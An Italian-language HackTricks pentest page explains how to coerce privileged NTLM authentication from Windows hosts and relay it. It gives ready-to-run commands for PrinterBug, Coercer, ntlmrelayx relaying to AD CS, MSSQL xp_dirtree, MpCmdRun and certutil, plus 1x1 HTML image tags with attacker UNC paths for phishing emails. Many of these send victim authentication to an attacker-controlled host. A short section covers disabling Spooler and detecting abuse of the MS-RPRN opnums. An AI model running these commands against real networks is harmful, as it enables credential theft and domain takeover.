# <span class="translation-source-anchor" id="force-ntlm-privileged-authentication"></span>Forzare l’autenticazione NTLM con privilegi

{{#include ../../banners/hacktricks-training.md}}

## SharpSystemTriggers

[**SharpSystemTriggers**](https://github.com/cube0x0/SharpSystemTriggers) è una **raccolta** di **trigger di autenticazione remota** scritti in C# usando il compilatore MIDL per evitare dipendenze di terze parti.

## <span class="translation-source-anchor" id="spooler-service-abuse"></span>Abuso del servizio Spooler

Se il servizio _**Print Spooler**_ è **abilitato,** puoi usare credenziali AD già note per **richiedere** al server di stampa del controller di dominio un **aggiornamento** sui nuovi processi di stampa e semplicemente dirgli di **inviare la notifica a un sistema qualsiasi**.\
Quando la stampante invia la notifica a sistemi arbitrari, deve **autenticarsi con** quel **sistema**. Pertanto, un aggressore può far sì che il servizio _**Print Spooler**_ si autentichi con un sistema arbitrario; durante questa autenticazione, il servizio **usa l’account del computer** .

Dietro le quinte, la classica primitiva **PrinterBug** sfrutta **`RpcRemoteFindFirstPrinterChangeNotificationEx`** tramite **`\\PIPE\\spoolss`**. L’aggressore apre prima un handle della stampante/del server, quindi inserisce un nome client fittizio in `pszLocalMachine`, così lo spooler di destinazione crea un canale di notifica **verso l’host controllato dall’aggressore**. Ecco perché l’effetto è una **coercizione dell’autenticazione in uscita** , non l’esecuzione diretta di codice.<sup>[[2]](#references)</sup>\
Se cerchi **RCE/LPE** nello spooler stesso, consulta [PrintNightmare](printnightmare.md). Questa pagina si concentra sulla **coercizione e il relay**.

### <span class="translation-source-anchor" id="finding-windows-servers-on-the-domain"></span>Individuare i server Windows nel dominio

Usa PowerShell per elencare gli host Windows. Di solito i server sono gli obiettivi prioritari, quindi concentrati prima su di loro:

```bash
Get-ADComputer -Filter {(OperatingSystem -like "*Windows Server*") -and (Enabled -eq $true)} -Properties DNSHostName |
  Select-Object -ExpandProperty DNSHostName > servers.txt
```

### <span class="translation-source-anchor" id="finding-spooler-services-listening"></span>Individuare i servizi Spooler in ascolto

Usando una versione leggermente modificata di [SpoolerScanner](https://github.com/NotMedic/NetNTLMtoSilverTicket) di @mysmartlogin (Vincent Le Toux), verifica se il servizio Spooler è in ascolto:

```bash
. .\Get-SpoolStatus.ps1
ForEach ($server in Get-Content servers.txt) {Get-SpoolStatus $server}
```

Puoi anche usare `rpcdump.py` su Linux e cercare il protocollo **MS-RPRN** :

```bash
rpcdump.py DOMAIN/USER:PASSWORD@SERVER.DOMAIN.COM | grep MS-RPRN
```

Oppure puoi testare rapidamente gli host da Linux con **NetExec/CrackMapExec**:

```bash
nxc smb targets.txt -u user -p password -M spooler
```

Se vuoi **enumerare le superfici di coercizione** invece di limitarti a verificare se l’endpoint dello spooler esiste, usa la **modalità di scansione di Coercer**:<sup>[[5]](#references)</sup>

```bash
coercer scan -u user -p password -d domain -t TARGET --filter-protocol-name MS-RPRN
coercer scan -u user -p password -d domain -t TARGET --filter-pipe-name spoolss
```

È utile perché vedere l’endpoint in EPM indica solo che l’interfaccia RPC di stampa è registrata. **Non** garantisce che ogni metodo di coercizione sia raggiungibile con i privilegi attuali né che l’host generi un flusso di autenticazione utilizzabile.

### <span class="translation-source-anchor" id="ask-the-service-to-authenticate-against-an-arbitrary-host"></span>Chiedere al servizio di autenticarsi con un host arbitrario

Puoi compilare [SpoolSample dal repository originale](https://github.com/leechristensen/SpoolSample).

```bash
SpoolSample.exe <TARGET> <RESPONDERIP>
```

oppure usare [**dementor.py di 3xocyte**](https://github.com/NotMedic/NetNTLMtoSilverTicket) o [**printerbug.py**](https://github.com/dirkjanm/krbrelayx/blob/master/printerbug.py) se usi Linux

```bash
python dementor.py -d domain -u username -p password <RESPONDERIP> <TARGET>
printerbug.py 'domain/username:password'@<Printer IP> <RESPONDERIP>
```

Con **Coercer** puoi indirizzare direttamente le interfacce dello spooler, senza dover indovinare quale metodo RPC sia esposto:<sup>[[5]](#references)</sup>

```bash
coercer coerce -u user -p password -d domain -t TARGET -l LISTENER --filter-protocol-name MS-RPRN
coercer coerce -u user -p password -d domain -t TARGET -l LISTENER --filter-method-name RpcRemoteFindFirstPrinterChangeNotificationEx
```

### <span class="translation-source-anchor" id="modern-rpc-over-tcp-callbacks"></span>Callback RPC-over-TCP moderni

Non dare per scontato che una chiamata `RpcRemoteFindFirstPrinterChangeNotificationEx` riuscita debba generare traffico sulla porta TCP/445. **Windows 11 22H2 e versioni successive usano RPC su TCP per le comunicazioni di stampa per impostazione predefinita**; RPC su named pipe è disabilitato, a meno che non venga riattivato da un criterio o da `RpcUseNamedPipeProtocol=1`. Di conseguenza, i listener legacy che supportano solo SMB possono segnalare che il trigger è stato inviato senza mai ricevere il callback. Microsoft documenta la porta TCP/135 (Endpoint Mapper) più le porte RPC dinamiche per le normali comunicazioni RPC di stampa; le organizzazioni possono limitare questo intervallo o selezionare una porta RPC di stampa fissa.<sup>[[10]](#references)</sup>

Le versioni attuali di **Impacket `ntlmrelayx.py`** includono un server relay RPC e un Endpoint Mapper essenziale, attivato per impostazione predefinita sulla porta TCP/135. Questo supporto è stato integrato nel giugno 2025 proprio in seguito alla dimostrazione di una catena PrinterBug-to-AD-CS, che consente di inoltrare il callback RPC autenticato anche quando la vittima non esegue il fallback a SMB/WebDAV.<sup>[[11]](#references)</sup>

Il supporto per il relay RPC/EPM è incluso in **Impacket 0.13.0 e versioni successive**. Prima di cercare di capire perché manca un listener TCP/135, verifica che non sia in esecuzione una versione precedente di `ntlmrelayx.py` installata tramite un pacchetto; nell'output della guida dovrebbero comparire entrambe le opzioni del server RPC.<sup>[[12]](#references)</sup>

```bash
python3 -m pip show impacket | grep '^Version:'
ntlmrelayx.py -h | grep -E -- '--rpc-port|--no-rpc-server'
```

```bash
# Recent Impacket: the RPC/EPM listener starts automatically on TCP/135
# Use --template DomainController instead when coercing a DC
sudo ntlmrelayx.py -t 'http://ca.corp.local/certsrv/certfnsh.asp' \
  --adcs --template Machine -smb2support

# Trigger after the listener is ready; use a name/address reachable by the victim
printerbug.py 'corp.local/user:password'@TARGET ATTACKER_FQDN
```

Nell'output del relay, cerca `Setting up RPC Server on port 135` e `RPCD: Received connection`. Se la chiamata RPC restituisce l'errore previsto, ma il listener non riceve nulla, controlla i criteri di trasporto RPC di stampa della vittima, il filtraggio del traffico in uscita, la risoluzione DNS e se un altro processo ha già occupato la porta TCP/135. Assicurati inoltre che `ntlmrelayx` non sia stato avviato con `--no-rpc-server`.

### <span class="translation-source-anchor" id="forcing-http-instead-of-smb-with-webclient"></span>Forzare HTTP invece di SMB con WebClient

Nei sistemi che usano ancora **RPC su named pipe** (build legacy o comportamento ripristinato tramite criteri), il PrinterBug classico in genere produce un'autenticazione **SMB** verso `\\attacker\share`, utile comunque per la **raccolta**, il **relay verso destinazioni HTTP** o il **relay quando la firma SMB è assente**.\
Tuttavia, il relay da **SMB a SMB** viene spesso bloccato dalla **firma SMB**, quindi gli operatori potrebbero preferire forzare l'autenticazione **HTTP/WebDAV** . Questa non è una soluzione di fallback per il comportamento RPC-over-TCP descritto sopra.

Se sul sistema di destinazione è in esecuzione il servizio **WebClient** , è possibile specificare il listener in un formato che induce Windows a usare **WebDAV su HTTP**:

```bash
printerbug.py 'domain/username:password'@TARGET 'ATTACKER@80/share'
coercer coerce -u user -p password -d domain -t TARGET -l ATTACKER --http-port 80 --filter-protocol-name MS-RPRN
```

È particolarmente utile in combinazione con **`ntlmrelayx --adcs`** o con altre destinazioni relay HTTP, perché evita di dipendere dalla possibilità di eseguire il relay SMB sulla connessione indotta. La condizione importante è che **WebClient sia in esecuzione** sulla vittima affinché la variante HTTP/WebDAV funzioni.

### <span class="translation-source-anchor" id="combining-with-unconstrained-delegation"></span>Combinazione con la delega non vincolata

Se un aggressore ha compromesso un computer configurato per la [delega non vincolata](unconstrained-delegation.md), può **indurre la stampante ad autenticarsi su quel computer**. Il **TGT** dell'account computer della stampante viene quindi memorizzato nella cache della memoria dell'host con delega non vincolata, da cui l'aggressore può recuperarlo e riutilizzarlo con [Pass the Ticket](pass-the-ticket.md).

### <span class="translation-source-anchor" id="detection-and-hardening-notes"></span>Note sul rilevamento e il rafforzamento della sicurezza

Il modo più affidabile per rimuovere PrinterBug da un controller di dominio, una PAW o un server che non stampa è arrestare e disabilitare il servizio Spooler. Dove la stampa è necessaria, rafforza la sicurezza di tutte le possibili destinazioni del relay (firma del server SMB, firma LDAP/vincolo del canale ed EPA sui servizi HTTP come AD CS), anziché presumere che bloccare la porta TCP/445 sul percorso del callback sia sufficiente.<sup>[[1]](#references)</sup>

```powershell
Stop-Service Spooler -Force
Set-Service Spooler -StartupType Disabled
```

Se l'host ha ancora bisogno della **stampa locale**, un controllo più circoscritto è il GPO `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`. Impedisce allo spooler di accettare connessioni da client remoti (e la condivisione delle stampanti), lasciando però il servizio disponibile localmente; riavviare lo spooler dopo averlo applicato, quindi ripetere i controlli di raggiungibilità MS-RPRN sopra indicati.<sup>[[13]](#references)</sup>

Il rilevamento dovrebbe correlare una chiamata autenticata all'UUID MS-RPRN `12345678-1234-abcd-ef00-0123456789ab`, in particolare opnum 62/65 con un valore di callback non locale, e una connessione SMB, HTTP o RPC in uscita immediata dall'host dello spooler. Definire una baseline delle **coppie UUID dell'interfaccia/opnum e origine/destinazione**, non limitarsi all'accesso a `\PIPE\spoolss`, perché gli stack di stampa attuali possono instradare il callback su RPC-over-TCP.<sup>[[1]](#references)[[10]](#references)[[11]](#references)</sup>

## <span class="translation-source-anchor" id="rpc-force-authentication"></span>Forzare l'autenticazione RPC

[Coercer](https://github.com/p0dalirius/Coercer)<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="rpc-unc-path-coercion-matrix-interfacesopnums-that-trigger-outbound-auth"></span>Matrice di coercizione tramite percorsi UNC RPC (interfacce/opnum che attivano l'autenticazione in uscita)
- MS-RPRN (protocollo remoto del sistema di stampa)
  - Pipe: \\PIPE\\spoolss
  - UUID IF: 12345678-1234-abcd-ef00-0123456789ab
  - Opnum: 62 RpcRemoteFindFirstPrinterChangeNotification; 65 RpcRemoteFindFirstPrinterChangeNotificationEx
  - Strumenti: PrinterBug / SpoolSample / Coercer<sup>[[1]](#references)[[6]](#references)</sup>
- MS-PAR (protocollo remoto asincrono del sistema di stampa)
  - Pipe: \\PIPE\\spoolss
  - UUID IF: 76f03f96-cdfd-44fc-a22c-64950a001209
  - Note: interfaccia di stampa asincrona sulla stessa pipe dello spooler; usare Coercer per enumerare i metodi raggiungibili su un determinato host<sup>[[1]](#references)[[6]](#references)</sup>
- MS-EFSR (protocollo remoto Encrypting File System)
  - Pipe: \\PIPE\\efsrpc (anche tramite \\PIPE\\lsarpc, \\PIPE\\samr, \\PIPE\\lsass, \\PIPE\\netlogon)
  - UUID IF: c681d488-d850-11d0-8c52-00c04fd90f7e ; df1941c5-fe89-4e79-bf10-463657acf44d
  - Opnum comunemente sfruttati: 0, 4, 5, 6, 7, 12, 13, 15, 16
  - Strumento: PetitPotam<sup>[[1]](#references)[[6]](#references)[[7]](#references)</sup>
- MS-DFSNM (gestione degli spazi dei nomi DFS)
  - Pipe: \\PIPE\\netdfs
  - UUID IF: 4fc742e0-4a10-11cf-8273-00aa004ae673
  - Numeri di operazione: 12 NetrDfsAddStdRoot; 13 NetrDfsRemoveStdRoot
  - Strumento: DFSCoerce<sup>[[1]](#references)[[6]](#references)[[8]](#references)</sup>
- MS-FSRVP (VSS remoto del file server)
  - Named pipe: \\PIPE\\FssagentRpc
  - UUID IF: a8e0653c-2744-4389-a61d-7373df8b2292
  - Numeri di operazione: 8 IsPathSupported; 9 IsPathShadowCopied
  - Strumento: ShadowCoerce<sup>[[1]](#references)[[6]](#references)[[9]](#references)</sup>
- MS-EVEN (accesso remoto a EventLog)
  - Named pipe: \\PIPE\\even
  - UUID IF: 82273fdc-e32a-18c3-3f78-827929dc23ea
  - Numero di operazione: 9 ElfrOpenBELW
  - Strumento: CheeseOunce<sup>[[1]](#references)</sup>

Nota: questi metodi accettano parametri che possono contenere un percorso UNC (ad es., `\\attacker\share`). Quando viene elaborato, Windows eseguirà l'autenticazione (nel contesto del computer/utente) a tale UNC, consentendo la cattura o il relay di NetNTLM.\
Per abusare dello spooler, **MS-RPRN opnum 65** rimane la primitiva più comune e meglio documentata, perché la specifica del protocollo dichiara esplicitamente che il server crea un canale di notifica verso il client specificato da `pszLocalMachine`.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="ms-even-elfropenbelw-opnum-9-coercion"></span>MS-EVEN: coercizione tramite ElfrOpenBELW (opnum 9)
- Interfaccia: MS-EVEN tramite \\PIPE\\even (UUID IF 82273fdc-e32a-18c3-3f78-827929dc23ea)<sup>[[3]](#references)</sup>
- Firma della chiamata: ElfrOpenBELW(UNCServerName, BackupFileName="\\\\attacker\\share\\backup.evt", MajorVersion=1, MinorVersion=1, LogHandle)<sup>[[4]](#references)</sup>
- Effetto: il sistema di destinazione tenta di aprire il percorso del registro di backup fornito e si autentica all'UNC controllato dall'attaccante.<sup>[[1]](#references)</sup>
- Uso pratico: forzare gli asset di Tier 0 (DC/RODC/Citrix/ecc.) a inviare NetNTLM, quindi inoltrarlo agli endpoint AD CS (scenari ESC8/ESC11) o ad altri servizi con privilegi elevati.<sup>[[1]](#references)</sup>

## PrivExchange

L'attacco `PrivExchange` è il risultato di una falla riscontrata nella **funzionalità `PushSubscription` di Exchange Server**. Questa funzionalità consente a qualsiasi utente del dominio con una casella di posta di costringere il server Exchange ad autenticarsi tramite HTTP presso un host specificato dal client.

Per impostazione predefinita, il **servizio Exchange viene eseguito come SYSTEM** e dispone di privilegi eccessivi (in particolare, ha **privilegi WriteDacl sul dominio prima del Cumulative Update 2019**). Questa falla può essere sfruttata per consentire il **relay delle informazioni a LDAP e, successivamente, l'estrazione del database NTDS del dominio**. Nei casi in cui non sia possibile inoltrare l'autenticazione a LDAP, questa vulnerabilità può comunque essere usata per inoltrarla e autenticarsi ad altri host all'interno del dominio. Lo sfruttamento riuscito di questo attacco garantisce accesso immediato all'amministratore di dominio con qualsiasi account utente di dominio autenticato.

## <span class="translation-source-anchor" id="inside-windows"></span>All'interno di Windows

Se ti trovi già all'interno della macchina Windows, puoi forzare Windows a connettersi a un server usando account con privilegi con:

### Defender MpCmdRun

```bash
C:\ProgramData\Microsoft\Windows Defender\platform\4.18.2010.7-0\MpCmdRun.exe -Scan -ScanType 3 -File \\<YOUR IP>\file.txt
```

### MSSQL

```sql
EXEC xp_dirtree '\\10.10.17.231\pwn', 1, 1
```

[MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner)

```shell
# Issuing NTLM relay attack on the SRV01 server
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on chain ID 2e9a3696-d8c2-4edd-9bcc-2908414eeb25
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -chain-id 2e9a3696-d8c2-4edd-9bcc-2908414eeb25 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on the local server with custom command
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth ntlm-relay 192.168.45.250
```

Oppure usa quest'altra tecnica: [https://github.com/p0dalirius/MSSQL-Analysis-Coerce](https://github.com/p0dalirius/MSSQL-Analysis-Coerce)

### Certutil

È possibile usare certutil.exe, un lolbin (binario firmato da Microsoft), per forzare l'autenticazione NTLM:

```bash
certutil.exe -syncwithWU  \\127.0.0.1\share
```

## <span class="translation-source-anchor" id="html-injection"></span>Iniezione HTML

### <span class="translation-source-anchor" id="via-email"></span>Tramite email

Se conosci l'**indirizzo email** dell'utente che accede alla macchina che vuoi compromettere, puoi semplicemente inviargli un'**email con un'immagine 1x1** come questa

```html
<img src="\\10.10.17.231\test.ico" height="1" width="1" />
```

Quando la vittima la apre, Windows tenta di autenticarsi.

### MitM

Se riesci a eseguire un attacco MitM e a iniettare HTML in una pagina visualizzata dalla vittima, prova a iniettare un'immagine come:

```html
<img src="\\10.10.17.231\test.ico" height="1" width="1" />
```

## <span class="translation-source-anchor" id="other-ways-to-force-and-phish-ntlm-authentication"></span>Altri modi per forzare e indurre con l'inganno l'autenticazione NTLM


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

## <span class="translation-source-anchor" id="cracking-ntlmv1"></span>Craccare NTLMv1

Se riesci a catturare [challenge NTLMv1, leggi qui come craccarle](../ntlm/index.html#ntlmv1-attack).\
_Ricorda che, per craccare NTLMv1, devi impostare la challenge di Responder su "1122334455667788"_



## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Unit 42 – La coercizione dell'autenticazione continua a evolversi](https://unit42.paloaltonetworks.com/authentication-coercion/)
- [2] [Microsoft – MS-RPRN: RpcRemoteFindFirstPrinterChangeNotificationEx (numero operazione 65)](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-rprn/eb66b221-1c1f-4249-b8bc-c5befec2314d)
- [3] [Microsoft – MS-EVEN: Protocollo di remoting di EventLog](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-even/55b13664-f739-4e4e-bd8d-04eeda59d09f)
- [4] [Microsoft – MS-EVEN: ElfrOpenBELW (numero operazione 9)](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-even/4db1601c-7bc2-4d5c-8375-c58a6f8fc7e1)
- [5] [p0dalirius – Coercer](https://github.com/p0dalirius/Coercer)
- [6] [p0dalirius – metodi di autenticazione forzata di Windows](https://github.com/p0dalirius/windows-coerced-authentication-methods)
- [7] [PetitPotam (MS-EFSR)](https://github.com/topotam/PetitPotam)
- [8] [DFSCoerce (MS-DFSNM)](https://github.com/Wh04m1001/DFSCoerce)
- [9] [ShadowCoerce (MS-FSRVP)](https://github.com/ShutdownRepo/ShadowCoerce)
- [10] [Microsoft – aggiornamenti della connessione RPC per la stampa in Windows 11](https://learn.microsoft.com/en-us/troubleshoot/windows-client/printing/windows-11-rpc-connection-updates-for-print)
- [11] [Fortra Impacket – server di relay RPC ed Endpoint Mapper per ntlmrelayx](https://github.com/fortra/impacket/pull/1974)
- [12] [Rilascio di Fortra Impacket 0.13.0](https://github.com/fortra/impacket/releases/tag/impacket_0_13_0)
- [13] [Microsoft – CSP dei criteri: consentire a Print Spooler di accettare connessioni client](https://learn.microsoft.com/en-us/windows/client-management/mdm/policy-csp-admx-printing2)
{{#include ../../banners/hacktricks-training.md}}
